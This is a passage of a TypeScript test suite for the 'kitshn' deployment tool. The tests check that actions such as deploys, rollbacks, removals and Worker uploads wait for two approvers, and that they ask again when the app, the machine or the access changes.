    expect((await send()).error?.code).toBe("offline");
    f.sites.offline = false;
    const id = crypto.randomUUID();
    const done = await send(id);
    expect(done).toMatchObject({ ok: true });
    f.restart();
    expect((await send(id)).error?.message).toContain("committed");
    expect(await send()).toMatchObject(asks);
    expect(f.sites.calls).toEqual(["restore"]);
  });

  scenario("asks again for a redeploy when the app belongs to another repository", async (f) => {
    const set = (repoId: string) => {
      const workload = { driver: "cf-worker", script: "api", repoId };
      putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    };
    set("42");
    const send = () => f.op("bot", "deploy.redeploy", { cardId: "api" });
    await both(f, (await send()).askId);
    set("43");
    const again = await send();
    expect(f.github.started, JSON.stringify(again)).toEqual([]);
    expect(again).toMatchObject(asks);
  });

  for (const [name, input] of [
    ["service.remove", { cardId: "svc" }],
    ["site.remove", { cardId: "pages" }],
    ["compose.remove", { ...shop, volumes: false }],
    ["cf-app.teardown", { cardId: "api" }],
  ] as const)
    scenario(`${name} asks again when a newer version runs since the approvals`, async (f) => {
      running(f);
      ended(f, "deploy", "succeeded", input.cardId, Date.UTC(2026, 11, 24, 10));
      const remove = () => f.op("bot", name, input);
      const asked = await remove();
      expect((await f.view("jo", asked.askId!))!.effects).toContain(
        "Removes the version from 24 Dec 2026, 10:00:00 UTC.",
      );
      await both(f, asked.askId);
      ended(f, "deploy", "succeeded", input.cardId, Date.UTC(2026, 11, 24, 11));
      const next = await remove();
      expect(next).toMatchObject(asks);
      expect(next.askId).not.toBe(asked.askId);
    });

  scenario("starts no workflow for a redeploy when the access ends while GitHub answers", async (f) => {
    const workload = { driver: "cf-worker", script: "api", repoId: "42" };
    putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    const send = () => f.op("bot", "deploy.redeploy", { cardId: "api" });
    await once(f, "deploy.redeploy", { cardId: "api" }, /its GitHub workflow builds it again/);
    expect(f.github.started).toEqual(["42"]);
    await both(f, (await send()).askId);
    f.github.onResolve = () => void f.unshare();
    expect((await send()).error?.message).toContain("before it was done");
    expect(f.github.started).toEqual(["42"]);
  });

  for (const [name, input] of [
    ["compose.rollback", shop],
    ["deploy.redeploy", shop],
    ["backup.run", shop],
    ["backup.restore", { ...shop, runId: "run-1", paths: ["data"] }],
  ] as const)
    scenario(`${name} does nothing when the access ends while it prepares`, async (f) => {
      running(f);
      const send = () => f.op("bot", name, input);
      await both(f, (await send()).askId);
      // The approvals are used up first, and only then it reads keys.
      f.sql.exec(`CREATE TRIGGER pauses AFTER UPDATE OF closed ON request_parents
        BEGIN INSERT OR REPLACE INTO meta (key, value) VALUES ('${PAUSE_MODE_KEY}', 'pause'); END`);
      expect((await send()).error?.message).toContain("before it was done");
      expect(f.sites.calls).toEqual([]);
    });

  scenario("restarts, rolls back and removes an app once each", async (f) => {
    running(f);
    await once(f, "compose.restart", shop, /every service of the app/);
    await once(f, "compose.rollback", shop, /Starts the release of: 20 Dec 2026/);
    // The machine gets the release that the page named.
    expect(f.sites.inputs.at(-1)).toMatchObject({ releaseTag: "20261220100000-aaaaaaa" });
    await once(f, "deploy.redeploy", shop, /Starts the release that runs now again/);
    await once(f, "compose.remove", { ...shop, volumes: true }, /stops answering at: shop\.example\.com/);
  });

  scenario("starts, stops and removes a service and a Site on a machine once each", async (f) => {
    running(f);
    await once(f, "service.start", { cardId: "svc" }, /svc/);
    await once(f, "service.stop", { cardId: "svc" }, /stops answering at: svc\.example\.com/);
    await once(f, "service.remove", { cardId: "svc" }, /stops answering at: svc\.example\.com/);
    await once(f, "site.rollback", { cardId: "pages" }, /does not know which one/);
    await once(f, "site.remove", { cardId: "pages" }, /stops answering at: pages\.example\.com/);
  });

  scenario("backs up and restores an app, and takes a Worker down", async (f) => {
    running(f);
    await once(f, "backup.run", shop, /shop/);
    const restore = { ...shop, runId: crypto.randomUUID(), paths: ["data"] };
    await once(f, "backup.restore", restore, /keeps what is there now as another backup/);
    await once(f, "cf-app.teardown", { cardId: "api" }, /api/);
  });

  scenario("asks nobody for what could not work after the approvals", async (f) => {
    running(f);
    const refused = async (name: string, input: object, says: string) => {
      const { error, askId } = await f.op("bot", name, input);
      expect(askId, name).toBeUndefined();
      expect(error?.message, name).toContain(says);
    };
    await refused("compose.remove", shop, "volumes");
    await refused("compose.rollback", { ...shop, releaseTag: "20200101000000-ccccccc" }, "keeps no release");
    ended(f, "backup", "failed");
    await refused("backup.restore", { ...shop, runId: "failed", paths: ["data"] }, "did not succeed");
    f.sites.offline = true;
    await refused("backup.run", shop, "is not connected");
    f.sql.exec("DELETE FROM plugin_kv");
    await refused("compose.rollback", shop, "holds no stored recipe");
    await refused("deploy.redeploy", shop, "Run in its repo");
    expect(f.requests()).toEqual([]);
    // Whoever may not ask learns none of this.
    const { error } = await f.op("kim", "compose.rollback", shop);
    expect(error?.message).not.toContain("recipe");
  });

  scenario("asks again when the app changed since it said what gets lost", async (f) => {
    running(f);
    const remove = () => f.op("bot", "compose.remove", { ...shop, volumes: true });
    const asked = await remove();
    expect((await f.view("jo", asked.askId!))!.effects).toEqual([
      "It stops answering at: shop.example.com",
      "Deletes the volumes.",
      "kitshn keeps no backup of this app.",
    ]);
    ended(f, "backup", "failed");
    expect((await remove()).askId).toBe(asked.askId);
    await both(f, asked.askId);
    ended(f, "backup", "succeeded");
    const next = await remove();
    expect(next).toMatchObject(asks);
    expect(next.askId).not.toBe(asked.askId);
    expect((await f.view("jo", next.askId!))!.effects).toHaveLength(2);
    expect(f.sites.calls).toEqual([]);
  });
});

describe("a Worker under a share that needs two approvals", () => {
  scenario("asks nobody for what the list of refused kinds names", async (f) => {
    const cardId = "api";
    for (const [op, input] of [
      ["site.go_back", { cardId, to: "2026-12-01T10:00:00Z" }],
      ["deploy.recipe_save", { ...RECIPE, cards: { app: cardId } }],
      ["site.deliveries", { cardId }],
    ] as const) {
      const { what, why } = notAsked(op)!;
      const { error } = await f.op("bot", op, input);
      expect(error?.message, op).toContain(`kitshn refuses ${what}: ${why}.`);
    }
    expect(f.requests()).toEqual([]);
  });

  scenario("asks both once for the whole plan, and goes live once", async (f) => {
    const asked = await f.deployWorker();
    expect(asked).toMatchObject({ ok: false, identityRequest: true, askId: expect.any(String) });
    expect((await f.deployWorker()).askId).toBe(asked.askId);
    const seen = await f.view("jo", asked.askId!);
    expect(seen).toMatchObject({ op: "cf-app.deploy", state: "pending" });
    expect(seen!.effects).toContain(
      "Files · This request covers exactly these 2 files of the app, and no others.",
    );
    await f.approve("owner", asked.askId);
    expect((await f.deployWorker()).askId).toBe(asked.askId);
    expect(f.workers.calls.filter((each) => !each.startsWith("GET"))).toEqual([]);
    await f.approve("jo", asked.askId);

    const started = await f.deployWorker();
    expect(started).toMatchObject({ ok: true, data: { upload: [["/about.html", "/index.html"]] } });
    expect(f.requests()).toEqual(["consumed"]);
    expect(outcomes(f)).toEqual(["committed"]);
    await f.uploadWorker(started.data.upload);
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { observedVersion: expect.any(String) } });
    expect(outcomes(f)).toEqual(["confirmed"]);
    expect(f.workers.uploads).toHaveLength(1);
    expect(f.requests()).toEqual(["consumed"]);
    // The approvals are used up, so the same files ask again.
    expect(await f.deployWorker()).toMatchObject({ ok: false, identityRequest: true });
  });

  scenario("goes on after a break, without another approval", async (f) => {
    await both(f, (await f.deployWorker()).askId);
    await f.uploadWorker((await f.deployWorker()).data.upload);
    f.workers.fail = { at: "PUT /accounts/acct/workers/scripts/api", after: true };
    expect(await f.deployWorker()).toMatchObject({ ok: false });
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { observedVersion: expect.any(String) } });
    expect(f.workers.uploads).toHaveLength(1);
    expect(outcomes(f)).toEqual(["confirmed"]);
  });

  for (const [name, change] of [
    ["the share goes", (f: Fixture) => f.unshare()],
    ["an approver leaves", (f: Fixture) => f.dropOwner()],
    ["kitshn pauses", (f: Fixture) => f.pause(true)],
  ] as const)
    scenario(`stops when ${name} before it is live`, async (f) => {
      await both(f, (await f.deployWorker()).askId);
      const { data } = await f.deployWorker();
      expect(data.upload).toHaveLength(1);
      change(f);
      expect((await f.op("bot", "cf-app.assets_upload", { cardId: "api" }, "x")).ok).toBe(false);
      expect((await f.deployWorker()).ok).toBe(false);
      expect(f.workers.uploads).toEqual([]);
    });

  scenario("goes on after new shares, before and after its start", async (f) => {
    const { askId } = await f.deployWorker();
    await f.approve("owner", askId);
    f.shareWith("kim", { targetId: "api" });
    await f.approve("jo", askId);
    const { data } = await f.deployWorker();
    f.shareWith("everyone", { targetId: "api", level: "view" });
    await f.uploadWorker(data.upload);
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { observedVersion: expect.any(String) } });
    expect(f.requests()).toEqual(["consumed"]);
  });

  scenario("asks again for another plan and after another version, and the older request ends", async (f) => {
    const first = await f.deployWorker();
    await both(f, first.askId);
    const other = await f.deployWorker(FILES, { module: "export default { other: true }" });
    expect(other).toMatchObject({ ok: false, identityRequest: true });
    expect(other.askId).not.toBe(first.askId);
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(1);
    f.workers.live("api", "somebody-else");
    const again = await f.deployWorker(FILES, { module: "export default { other: true }" });
    expect(again.askId).not.toBe(other.askId);
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(1);
  });

  scenario("asks again once when the second yes comes after another version went live", async (f) => {
    const first = await f.deployWorker();
    await f.approve("owner", first.askId);
    f.workers.live("api", "somebody-else");
    await f.approve("jo", first.askId);
    const next = await f.deployWorker();
    expect(next).toMatchObject({ ok: false, identityRequest: true });
    expect(next.askId).not.toBe(first.askId);
    // One new request, which both have to answer, and the old one can start nothing any more.
    expect((await f.deployWorker()).askId).toBe(next.askId);
    expect(f.requests()).toHaveLength(2);
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(1);
    await f.approve("jo", next.askId);
    expect((await f.deployWorker()).askId).toBe(next.askId);
    expect(f.workers.uploads).toEqual([]);
    await f.approve("owner", next.askId);
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { upload: expect.any(Array) } });
  });

  scenario(
    "starts its workflow run again after the last approval, and asks nothing before the deploy",
    async (f) => {
      f.share(TWO, { who: "shop" });
      for (const [cardId, driver] of [
        ["api", "cf-worker"],
        ["site", "site"],
        ["app", "compose"],
      ]) {
        const input = { cardId, key: "app", hostnames: [], driver };
        expect(await f.run("9", FILES, { name: "deploy.ensure_card", input })).toMatchObject({
          ok: true,
          data: { created: false },
        });
      }
      const call = { name: "cf-app.deploy", input: await f.workerPlan() };
      const asked = await f.run("9", FILES, call);
      expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
      await both(f, asked.askId);
      await f.settle();
      expect(f.github.started).toEqual(["9"]);
      expect(await f.run("9", FILES, call)).toMatchObject({ ok: true, data: { upload: expect.any(Array) } });
    },
  );

  for (const [name, change] of [
    [
      "nobody can read the live version",
      (f: Fixture) => (f.workers.fail = { at: "/versions/", status: 503 }),
    ],
    [
      "another version goes live right after it",
      ({ workers }: Fixture) => {
        const upload = workers.upload;
        Object.assign(workers, {
          upload: async (...call: Parameters<typeof upload>) => {
            await upload(...call);
            workers.live("api", "somebody-else");
          },
        });
      },
    ],
  ] as const)
    scenario(`is not confirmed when ${name}`, async (f) => {
      await both(f, (await f.deployWorker()).askId);
      await f.uploadWorker((await f.deployWorker()).data.upload);
      change(f);
      expect((await f.deployWorker()).data).toEqual({ script: "api" });
      expect(outcomes(f)).toEqual(["committed"]);
    });

  scenario("uses no approvals up for a request ID that already has another request", async (f) => {
    const call = async () =>
      (
        await f.post("bot", "/op/cf-app.deploy", JSON.stringify(await f.workerPlan()), {
          "x-kitshn-request-id": "one",
        })
      ).json<Answer>();
    f.share([approval("owner")]);
    expect((await call()).askId).toEqual(expect.any(String));
    f.share(TWO);
    const other = await f.deployWorker();
    await both(f, other.askId);
    expect(await call()).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([null]);
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { upload: expect.any(Array) } });
  });

  scenario("is refused without such a share, before kitshn asks Cloudflare", async (f) => {
    f.unshare();
    expect(await f.deployWorker()).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.workers.calls).toEqual([]);
  });
});

describe("a new app under a share that needs two approvals", () => {
  const recipe = (driver: string, more: object = {}) => ({
    cardId: "web",
    key: "app",
    driver,
    hostnames: [],
    suggest: { room: "Garden" },
    ...more,
  });
  const ensure = (f: Fixture, driver = "site", more: object = {}) =>
    f.op("bot", "deploy.ensure_card", recipe(driver, more));
  /** Deploy machines with these machines. The owner controls them through the Room kitshn. */
  const machines = (f: Fixture, ...ids: string[]) => {
    const leaves = ids.map((id) => {
      putCard(f.sql, card(id, { roomId: "shed", capabilities: { place: { name: id } } }));
      putMember(f.sql, {
        kind: "leaf",
        id: "m-" + id,
        verifier: "place",
        externalId: id,
        body: { name: id },
      });
      return "m-" + id;
    });
    putMember(f.sql, { kind: "set", id: "label:deploy", body: { name: "Deploy machines" } });
    for (const leaf of leaves) addMemberEdge(f.sql, "label:deploy", leaf);
  };
  const place = (f: Fixture) =>
    f.sql.exec("SELECT place_id FROM cards WHERE id='web'").toArray()[0]?.["place_id"];
  const wires = (f: Fixture) =>
    f.sql
      .exec("SELECT who, level FROM wires WHERE target_kind='card' AND target_id='web' ORDER BY who")
      .toArray();
  const effects = async (f: Fixture, asked: Answer) => (await f.view("jo", asked.askId!))!.effects.join("\n");

  for (const [driver, deploy] of [
    ["site", (f: Fixture) => f.releaseOf("web", {}).deploy()],
    [
      "cf-worker",
      async (f: Fixture) => f.op("bot", "cf-app.deploy", { ...(await f.workerPlan()), cardId: "web" }),
    ],
    ["compose", (f: Fixture) => f.deployApp("a", {}, { cardId: "web", hostnames: ["web.example.com"] })],
  ] as const)
    scenario(`asks both once to make it (${driver}), and again for its files`, async (f) => {
      machines(f, "box");
      const hostnames = driver === "site" ? [] : ["web.example.com"];
      const make = () => ensure(f, driver, { hostnames });
      const asked = await make();
      expect(asked).toMatchObject(asks);
      expect((await make()).askId).toBe(asked.askId);
      const page = await effects(f, asked);
      expect(page).toContain(driver === "compose" ? "It runs on the machine box." : "It runs on Cloudflare.");
      expect(page).toContain("Its first deploy asks again, for the files.");
      expect(page).not.toMatch(/containers|outside APIs/);
      await f.approve("owner", asked.askId);
      expect((await make()).askId).toBe(asked.askId);
      expect(place(f)).toBeUndefined();
      await f.approve("jo", asked.askId);
      expect(await make()).toMatchObject({
        ok: true,
        data: { created: true, roomId: "garden", placeId: driver === "compose" ? "box" : "place-edge" },
      });
      expect(outcomes(f)).toEqual(["confirmed"]);
      // Two people said yes to this app. They did not say that its next deploy needs nobody.
      expect(wires(f)).toEqual([]);
      expect(await make()).toMatchObject({ ok: true, data: { created: false } });
      const next = await deploy(f);
      expect(next.error).toBeUndefined();
      expect(next.askId).not.toBe(asked.askId);
      expect(f.requests()).toEqual(["consumed", null]);
    });

  scenario("asks for a new service only with a machine that its deployer may run commands on", async (f) => {
    machines(f, "box");
    const refused = await ensure(f, "service");
    expect(refused.error?.message).toContain("card:box");
    expect(f.requests()).toEqual([]);
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: { name: "box" } } }));
    f.changed();
    const asked = await ensure(f, "service");
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    expect(await ensure(f, "service")).toMatchObject({ ok: true, data: { created: true, placeId: "box" } });
    expect(await ensure(f, "service")).toMatchObject({ ok: true, data: { created: false } });
    expect(f.requests()).toEqual(["consumed"]);
  });

  scenario("takes a machine that one of the approvers can give alone, and no other one", async (f) => {
    machines(f, "box");
    // Both control the Garden only.
    f.grant("garden", "kim");
    f.share([approval("jo"), approval("kim")]);
    const refused = await ensure(f, "compose");
    expect(refused.error?.message).toContain("needs control on card:box");
    expect(refused.error?.message).not.toContain("room:garden");
    // A right that asks for a passkey is not one that its holder can lend.
    f.grant("shed", "kim", { needsPasskey: true });
    expect(await ensure(f, "compose")).toMatchObject({ ok: false, error: { code: "refused" } });
    f.grant("shed", "kim", { asks: "owner" });
    expect(await ensure(f, "compose")).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([]);
    f.grant("shed", "kim");
    const asked = await ensure(f, "compose");
    expect(asked.error).toBeUndefined();
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    // Kim cannot give it any more, so the two approvals make nothing.
    f.grant("shed", "kim", { level: "view" });
    expect(await ensure(f, "compose")).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(place(f)).toBeUndefined();
  });

  scenario("needs more of the approver for settings of the machine itself", async (f) => {
    machines(f, "box");
    f.grant("garden", "kim");
    f.share([approval("jo"), approval("kim")]);
    f.grant("shed", "kim", { ops: ["deploy.*"] });
    expect((await ensure(f, "compose")).error).toBeUndefined();
    const more = { hostAccess: ["devices"] };
    expect(await ensure(f, "compose", more)).toMatchObject({ ok: false, error: { code: "refused" } });
    f.grant("shed", "kim");
    const asked = await ensure(f, "compose", more);
    expect(asked).toMatchObject(asks);
    expect(await effects(f, asked)).toContain(
      "Outside its containers: Direct access to a device of the machine (devices)",
    );
    // The newer request took the place of the first one.
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(1);
  });

  scenario("takes an address in a zone that only an approver may use", async (f) => {
    const hostnames = ["web.example.com"];
    f.grant("garden", "kim");
    f.share([approval("jo"), approval("kim")]);
    const refused = await ensure(f, "site", { hostnames });
    expect(refused.error?.message).toContain("needs use on card:zone-example_com");
    f.grant("zone-example_com", "jo", { targetKind: "card", level: "use" });
    const asked = await ensure(f, "site", { hostnames });
    expect(asked.error).toBeUndefined();
    expect(await effects(f, asked)).toContain("web.example.com");
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    expect(await ensure(f, "site", { hostnames })).toMatchObject({ ok: true, data: { created: true } });
  });

  scenario("asks both for their machine when the deployer has a Room of its own", async (f) => {
    machines(f, "box");
    // Nobody has to control the Room of the deployer to say yes for the machine.
    putRoom(f.sql, { id: "den", name: "Den", parentRoomId: null });
    f.grant("den", "bot");
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const more = { hostnames: ["web.example.com"], hostAccess: ["devices"], suggest: { room: "Den" } };
    f.grant("zone-example_com", "bot", { targetKind: "card", level: "use" });
    const asked = await ensure(f, "compose", more);
    expect(asked).toMatchObject({ ...asks, identityRequest: true });
    const page = await effects(f, asked);
    expect(page).toContain("so it can deploy to the new app without asking again");
    expect(page).not.toContain("asks again, for the files");
    await both(f, asked.askId);
    // The own part counts until the app is there. Without it, the owner would lend the Room, which nobody read yet.
    f.grant("den", "bot", { level: "view" });
    const lent = await ensure(f, "compose", more);
    expect(lent).toMatchObject(asks);
    expect(lent.askId).not.toBe(asked.askId);
    expect(place(f)).toBeUndefined();
    expect((await f.op("bot", "ask.read", { askId: asked.askId })).data.state).not.toBe("approved");
    f.grant("den", "bot");
    const again = await ensure(f, "compose", more);
    if (again.askId) await both(f, again.askId);
    expect(await ensure(f, "compose", more)).toMatchObject({ ok: true, data: { placeId: "box" } });
    const next = await f.deployApp("a", {}, { cardId: "web", hostnames: ["web.example.com"] });
    expect(next).toMatchObject({ ok: true });
  });

  scenario("asks nobody when another machine that fits is open to the deployer", async (f) => {
    machines(f, "box", "attic");
    f.grant("garden", "bot");
    f.grant("attic", "bot", { targetKind: "card" });
    f.share(TWO, { targetKind: "card", targetId: "box" });
    expect(await ensure(f, "compose")).toMatchObject({ ok: true, data: { placeId: "attic" } });
    expect(f.requests()).toEqual([]);
  });

  scenario("asks both for their zone when the deployer has a Room of its own", async (f) => {
    f.grant("garden", "bot");
    f.grant("zone-example_com", "jo", { targetKind: "card", level: "use" });
    f.share(TWO, { targetKind: "card", targetId: "zone-example_com", level: "use" });
    const more = { hostnames: ["web.example.com"] };
    const asked = await ensure(f, "site", more);
    expect(asked).toMatchObject({ ...asks, identityRequest: true });
    await both(f, asked.askId);
    expect(await ensure(f, "site", more)).toMatchObject({ ok: true, data: { created: true } });
  });

  scenario(
    "names the verification of a share, also before anything else read the login settings",
    async (f) => {
      const verify = { kind: "verification", methods: ["access-passkey"], maxAgeMs: null } as const;
      f.share([...TWO, verify], { who: "kim" });
      Object.assign(f.flags, { passkeys: false, late: true });
      const refused = await f.op("kim", "deploy.ensure_card", recipe("site"));
      expect(refused.error?.message).toContain("asks you to verify");
    },
  );

  scenario("keeps the machine that the approvers read, also while it sleeps", async (f) => {
    machines(f, "box", "attic");
    f.awake.add("box");
    const asked = await ensure(f, "compose");
    expect(await effects(f, asked)).toContain("on the machine box");
    f.awake.delete("box");
    f.awake.add("attic");
    expect((await ensure(f, "compose")).askId).toBe(asked.askId);
    await both(f, asked.askId);
    expect(await ensure(f, "compose")).toMatchObject({ ok: true, data: { placeId: "box" } });
  });

  scenario("makes nothing when somebody made the app meanwhile", async (f) => {
    const asked = await ensure(f);
    await both(f, asked.askId);
    putCard(f.sql, card("web", { roomId: "shed" }));
    expect(await ensure(f)).toMatchObject({ ok: false, error: { code: "refused" } });
    expect((await f.op("bot", "ask.read", { askId: asked.askId })).data.state).not.toBe("approved");
    expect(outcomes(f)).toEqual([]);
  });

  scenario("asks again for another recipe, and not for another release of it", async (f) => {
    const asked = await ensure(f, "site", { releaseDigest: "a".repeat(64) });
    expect((await ensure(f, "site", { releaseDigest: "b".repeat(64) })).askId).toBe(asked.askId);
    const other = await ensure(f, "site", {
      envSummary: [{ key: "TOKEN", kind: "secret", optional: false }],
    });
    expect(other).toMatchObject(asks);
    expect(other.askId).not.toBe(asked.askId);
    // Another app in the same Room has a request of its own.
    expect(await ensure(f, "site", { cardId: "blog" })).toMatchObject(asks);
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(2);
  });

  scenario("gives the suggested shares that an approver can give, and names the rest", async (f) => {
    const suggest = {
      room: "Lab",
      wires: [
        { who: { kind: "everyone" }, level: "view" },
        { who: { kind: "email", email: "new@example.com" }, level: "use" },
        { who: { kind: "member", name: "Nobody" }, level: "view" },
      ],
    };
    f.grant("garden", "kim");
    f.share([approval("jo"), approval("kim")]);
    const input = { suggest: { ...suggest, room: "Garden" } };
    const asked = await ensure(f, "site", input);
    expect(asked.error).toBeUndefined();
    const page = await effects(f, asked);
    expect(page).toContain("Anyone, also without a login, may open it.");
    expect(page).toContain("Left out: the Wire for new@example.com: a new Member needs control on kitshn.");
    expect(page).toContain("Left out: the Wire for Nobody: no Member named Nobody.");
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    expect(await ensure(f, "site", input)).toMatchObject({
      ok: true,
      data: { created: true, skipped: [expect.stringContaining("Nobody"), expect.any(String)] },
    });
    expect(wires(f)).toEqual([{ who: "everyone", level: "view" }]);

    // The owner can add a person.
    f.share(TWO);
    const more = { ...input, cardId: "blog" };
    const next = await ensure(f, "site", more);
    await both(f, next.askId);
    expect((await ensure(f, "site", more)).data.skipped).toEqual([expect.stringContaining("Nobody")]);
    expect(f.sql.exec("SELECT 1 FROM wires WHERE target_id='blog'").toArray()).toHaveLength(2);
  });

  const computer = (f: Fixture, key: string) =>
    putCard(
      f.sql,
      card("box", { roomId: "shed", capabilities: { place: { name: "box", machine: { key } } } }),
    );
  const den = (f: Fixture, name = "Den") => {
    putRoom(f.sql, { id: "den", name, parentRoomId: null });
    f.grant("den", "bot");
  };
  /** The two approvals were for something else: the same call asks again, and nothing was made. */
  const asksAnew = async (f: Fixture, asked: Answer, again: Answer) => {
    // A call that finds its request ended says so once.
    expect(again.ok).toBe(false);
    expect(place(f)).toBeUndefined();
    expect(outcomes(f)).toEqual([]);
    if (again.askId) expect(again.askId).not.toBe(asked.askId);
  };

  for (const role of ["who", "asks"] as const)
    scenario(`asks again when the people behind a suggested share change (${role})`, async (f) => {
      putMember(f.sql, { kind: "set", id: "team", body: { name: "Team" } });
      addMemberEdge(f.sql, "team", "kim");
      const wire =
        role === "who"
          ? { who: { kind: "member", name: "Team" }, level: "control" }
          : { who: { kind: "email", email: "jo@example.com" }, level: "control", asks: "Team" };
      const input = { suggest: { room: "Garden", wires: [wire] } };
      const asked = await ensure(f, "site", input);
      await both(f, asked.askId);
      addMemberEdge(f.sql, "team", role === "who" ? "everyone" : "bot");
      await asksAnew(f, asked, await ensure(f, "site", input));
    });

  scenario("asks again when another computer is the machine that an approver lends", async (f) => {
    machines(f, "box");
    computer(f, "key-1");
    const asked = await ensure(f, "compose");
    await both(f, asked.askId);
    computer(f, "key-2");
    await asksAnew(f, asked, await ensure(f, "compose"));
  });

  scenario("asks again when the Room of the deployer opens to more people", async (f) => {
    machines(f, "box");
    den(f);
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const more = { suggest: { room: "Den" } };
    const asked = await ensure(f, "compose", more);
    await both(f, asked.askId);
    f.grant("den", "everyone", { level: "view" });
    const again = await ensure(f, "compose", more);
    await asksAnew(f, asked, again);
    const open = again.askId ? again : await ensure(f, "compose", more);
    const view = await f.view("owner", open.askId!);
    expect(view!.decision!.lines).toContainEqual({
      kind: "public",
      text: "Anyone on the internet can open what is in the Room Den.",
    });
  });

  scenario("lends no right to add people that asks its holder for a passkey", async (f) => {
    f.grant("garden", "kim");
    f.grant(KITSHN_ROOM_ID, "kim", { needsPasskey: true });
    f.share([approval("jo"), approval("kim")]);
    const input = {
      suggest: {
        room: "Garden",
        wires: [{ who: { kind: "email", email: "new@example.com" }, level: "use" }],
      },
    };
    const asked = await ensure(f, "site", input);
    expect(await effects(f, asked)).toContain("a new Member needs control on kitshn");
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    expect(await ensure(f, "site", input)).toMatchObject({ ok: true, data: { created: true } });
    expect(f.sql.exec("SELECT 1 FROM members WHERE external_id='new@example.com'").toArray()).toEqual([]);
  });

  scenario("takes an address and a new person beside the Room of the deployer", async (f) => {
    machines(f, "box");
    den(f);
    // Jo controls the machine, and neither the Room nor the zone.
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const input = {
      hostnames: ["web.example.com"],
      suggest: { room: "Den", wires: [{ who: { kind: "email", email: "new@example.com" }, level: "use" }] },
    };
    const asked = await ensure(f, "compose", input);
    expect(asked).toMatchObject(asks);
    const page = await effects(f, asked);
    expect(page).toContain("The person new@example.com may use it. This makes a new Member.");
    expect(page).not.toContain("Left out");
    await both(f, asked.askId);
    expect(await ensure(f, "compose", input)).toMatchObject({
      ok: true,
      data: { created: true, skipped: [] },
    });
  });

  scenario("names no Room and no Card that an approver cannot see", async (f) => {
    machines(f, "box");
    den(f, "Secret Plans");
    putCard(
      f.sql,
      card("sec", { name: "Secret Payroll", roomId: "den", capabilities: { workload: { driver: "site" } } }),
    );
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const asked = await ensure(f, "compose", { suggest: { room: "den" } });
    const app = JSON.stringify(await f.view("jo", asked.askId!));
    expect(app).toContain('in the Room den"');
    expect(app).not.toContain("Secret");

    f.shareWith("jo", { targetId: "zone-example_com" });
    f.share(TWO, { targetKind: "card", targetId: "zone-example_com", level: "use" });
    const files = await f.releaseOf("sec", { hostnames: ["sec.example.com"] }).deploy();
    const release = JSON.stringify(await f.view("jo", files.askId!));
    expect(release).toContain("sec.example.com");
    expect(release).not.toContain("Secret");
    // Who sees the Room reads its name.
    f.grant("den", "jo", { level: "view" });
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const named = await ensure(f, "compose", { suggest: { room: "den" } });
    expect((await f.view("jo", named.askId!))!.text).toContain('in the Room "Secret Plans"');
  });

  describe("beside a share that asks one person", () => {
    const one = async (f: Fixture, asked: Answer) => {
      expect(asked).toMatchObject(asks);
      expect(asked.identityRequest).toBeUndefined();
      expect(f.requests()).toEqual([]);
    };
    scenario("asks that person, who can give the zone too", async (f) => {
      f.unshare();
      f.grant("garden", "bot", { asks: "owner" });
      f.shareWith("jo", { targetId: "zone-example_com" });
      f.share(TWO, { targetKind: "card", targetId: "zone-example_com", level: "use" });
      await one(f, await ensure(f, "site", { hostnames: ["web.example.com"] }));
    });
    scenario("asks that person, who can pick the machine", async (f) => {
      machines(f, "box");
      f.unshare();
      f.grant("garden", "bot", { asks: "owner" });
      f.grant("shed", "jo");
      f.share(TWO, { targetKind: "card", targetId: "box" });
      await one(f, await ensure(f, "compose"));
    });
    scenario("asks the others when that person cannot give the rest", async (f) => {
      machines(f, "box");
      f.unshare();
      // Kim controls the Garden only.
      f.grant("garden", "kim");
      f.grant("garden", "bot", { asks: "kim" });
      f.grant("shed", "jo");
      f.share(TWO, { targetKind: "card", targetId: "box" });
      const asked = await ensure(f, "compose");
      expect(asked).toMatchObject({ ...asks, identityRequest: true });
      for (const who of ["owner", "jo", "kim"]) {
        expect((await ensure(f, "compose")).askId).toBe(asked.askId);
        await f.approve(who, asked.askId);
      }
      expect(await ensure(f, "compose")).toMatchObject({ ok: true, data: { placeId: "box" } });
    });
    scenario("still takes a machine that such a share also covers", async (f) => {
      machines(f, "box");
      // Jo controls the Garden only, and the share of the machine asks the owner alone.
      f.grant("box", "bot", { targetKind: "card", asks: "owner" });
      const asked = await ensure(f, "compose");
      expect(asked).toMatchObject({ ...asks, identityRequest: true });
      await both(f, asked.askId);
      expect(await ensure(f, "compose")).toMatchObject({ ok: true, data: { placeId: "box" } });
    });
    scenario("takes a machine that somebody can approve", async (f) => {
      machines(f, "attic", "box");
      // Kim cannot approve for the attic, and nobody else is asked for it.
      f.grant("attic", "bot", { targetKind: "card", asks: "kim" });
      f.grant("garden", "kim");
      f.share([approval("jo"), approval("kim")]);
      f.grant("box", "jo", { targetKind: "card" });
      const asked = await ensure(f, "compose");
